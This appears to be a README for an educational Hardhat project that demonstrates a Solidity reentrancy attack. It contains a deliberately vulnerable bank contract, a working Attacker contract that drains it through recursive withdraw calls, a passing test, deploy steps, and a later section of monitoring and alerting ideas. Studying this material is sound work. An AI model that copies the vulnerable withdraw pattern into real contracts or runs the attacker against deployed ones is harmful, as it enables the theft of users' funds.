# Reentrancy Attack Demonstration in Solidity

This project is a simple demonstration of a reentrancy attack in Solidity, using Hardhat for testing. The example consists of two contracts: `VulnerableBank` and `Attacker`.

## Contracts

### VulnerableBank

The `VulnerableBank` contract simulates a very simple bank that allows users to deposit and withdraw Ether. However, it has a critical security flaw that allows for a reentrancy attack.

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.5.0;

contract VulnerableBank {
mapping(address => uint) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint amount = balances[msg.sender];
        (bool success, ) = msg.sender.call.value(amount)("");
        require(success);
        balances[msg.sender] = 0;
    }
}
```

In the withdraw function, the contract sends the amount of Ether to the caller before zeroing out their balance. This allows a malicious contract to recursively call the withdraw function and drain the VulnerableBank contract of all its Ether.

### Attacker

The Attacker contract is designed to exploit the reentrancy vulnerability in the VulnerableBank contract.

```
pragma solidity ^0.5.0;

import "./VulnerableBank.sol";

contract Attacker {
VulnerableBank public vulnerableBank;

    constructor(address _vulnerableBank) public {
        vulnerableBank = VulnerableBank(_vulnerableBank);
    }

    function attack() public payable {
        require(msg.value > 0);
        vulnerableBank.deposit.value(msg.value)();
        vulnerableBank.withdraw();
    }

    function () external payable {
        if (address(vulnerableBank).balance >= 1 ether) {
            vulnerableBank.withdraw();
        }
    }

    function getBalance() public view returns (uint) {
        return address(this).balance;
    }

}
```

The`attack`function of the`Attacker`contract calls the`deposit`and`withdraw`functions of the`VulnerableBank` contract. The fallback function then checks if the balance of the VulnerableBank contract is greater than or equal to 1 Ether, and if so, it recursively calls the withdraw function, thereby draining the VulnerableBank contract of its Ether.

## Testing

The test script reentrancyAttack.js uses Hardhat to test the reentrancy attack.

```
const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Reentrancy Attack", function () {
let vulnerableBank;
let attacker;
let accounts;

    beforeEach(async function () {
        accounts = await ethers.getSigners();

        const VulnerableBank = await ethers.getContractFactory("VulnerableBank");
        vulnerableBank = await VulnerableBank.deploy();
        await vulnerableBank.deployed();

        const Attacker = await ethers.getContractFactory("Attacker");
        attacker = await Attacker.deploy(vulnerableBank.address);
        await attacker.deployed();
    });

    it("should perform a reentrancy attack", async function () {
        // Deposit additional ether into VulnerableBank
        await vulnerableBank.connect(accounts[0]).deposit({ value: ethers.utils.parseEther("1") });

        await attacker.connect(accounts[1]).attack({ value: ethers.utils.parseEther("1") });

        // Now expect the attacker's balance to be above the 1 ether they initially sent
        expect(await attacker.getBalance()).to.be.above(ethers.utils.parseEther("1"));
        expect(await vulnerableBank.balances(accounts[1].address)).to.equal(0);
    });

    it("should have 0 balance in VulnerableBank after the attack", async function () {
        // Check the balance of VulnerableBank after the attack
        expect(await ethers.provider.getBalance(vulnerableBank.address)).to.equal(0);
    });
});
```

In the test, the VulnerableBank and Attacker contracts are deployed, and then the attack function is called. After the attack, the test checks that the Attacker contract's balance is greater than the 1 Ether initially sent and that the VulnerableBank contract's balance is 0.

## Running the Test

Follow these steps to run the test:

1. **Install Node.js and npm:** Ensure that you have Node.js and npm installed on your machine. You can download Node.js and npm from [here](https://nodejs.org/en/download/).

2. **Install Hardhat:** Install Hardhat, which is a development environment to compile, deploy, test, and debug your Ethereum software. Run this command in your terminal to install Hardhat globally:

```
npm install --global hardhat
```

3. **Clone the repository:** Clone this GitHub repository to your local machine.

4. **Install dependencies:** Navigate to the root directory of the cloned repository and install the necessary dependencies:

```
cd code-solidity-reentrancy-demo
npm install
```

5. **Run the test:** Now you can run the test:

```
npx hardhat test
```

The test command will compile your contracts and run the test files located in the test directory.

## Deploying the contracts

### To deploy again (if needed)

npx hardhat run scripts/deploy.js --network localhost

### To run tests

npx hardhat test --network localhost

### To interact via Hardhat console

npx hardhat console --network localhost

# Interacting with the contracts

### **`deploy-attacker.js`** - Attacker Contract Deployment

- ✅ Deploys Attacker contract targeting VulnerableBank
- ✅ Validates deployment and connection to target
- ✅ Provides deployment summary and testing info

### **`interact-attacker.js`** - Attacker Contract Functions

**All Attacker Functions:**

- ✅ `attack()` - Execute reentrancy attack with ETH amount
- ✅ `getBalance()` - Check attacker contract's ETH balance
- ✅ Fallback function - Handles reentrancy callbacks
- ✅ `vulnerableBank()` - Get target bank address

### **`complete-demo.js`** - Full Attack Scenario

- ✅ Complete end-to-end demonstration
- ✅ Deploys both contracts
- ✅ Sets up victims and deposits
- ✅ Executes reentrancy attack
- ✅ Analyzes results and demonstrates admin responses

1. **Deploy VulnerableBank:**

```bash
npx hardhat run scripts/deploy.js --network localhost
```

2. **Test all VulnerableBank setter functions:**

```bash
npx hardhat run scripts/interact-vulnerable-bank.js --network localhost
```

3. **Deploy Attacker contract:**

```bash
npx hardhat run scripts/deploy-attacker.js --network localhost
```

4. **Execute reentrancy attack:**

```bash
npx hardhat run scripts/interact-attacker.js --network localhost
```

5. **Or run complete demo (everything at once):**

```bash
npx hardhat run scripts/complete-demo.js --network besuPrivateNetwork
```

# Cloud Area Demonstration

## Monitoring related User stories + alert ideas

1. **As a security engineer**, I want to be alerted if **any privileged action** happens, so I can quickly verify it was intended.
   **Monitor these function calls:**
   - `pause()` / `unpause()`
   - `setBlacklist(address,bool)`
   - `setWithdrawalLimit(uint256)`
   - `setFeeBps(uint16)` / `setFeeCollector(address)`
   - `adminSensitiveOperation(bytes32)`
   - `transferOwnership(address)` / `acceptOwnership()`
   - `emergencyWithdraw(uint256)` / `sweepETH(address)`
     **Why:** These change security posture, affect funds, or change control.
2. **As a compliance officer**, I want to track **policy changes**.
   **Monitor:** `setWithdrawalLimit`, `setBlacklist`, `setFeeBps`, `setFeeCollector`.
   **Why:** These affect user entitlements, fees, or access.
3. **As an incident responder**, I want immediate alerts on **emergency procedures**.
   **Monitor:** `pause`, `emergencyWithdraw`, `sweepETH`.
   **Why:** These imply an incident or large fund movement.

---

## Example methods for which the alert rule (function call) can be configured

- `pause()`
- `unpause()`
- `transferOwnership(address)`
- `acceptOwnership()`
- `setFeeBps(uint16)`
- `setFeeCollector(address)`
- `setWithdrawalLimit(uint256)`
- `setBlacklist(address,bool)`
- `adminSensitiveOperation(bytes32)`
- `emergencyWithdraw(uint256)`
- `sweepETH(address)`
- `withdrawCtmBalance()` ← vulnerable one with reentrancy bug

---
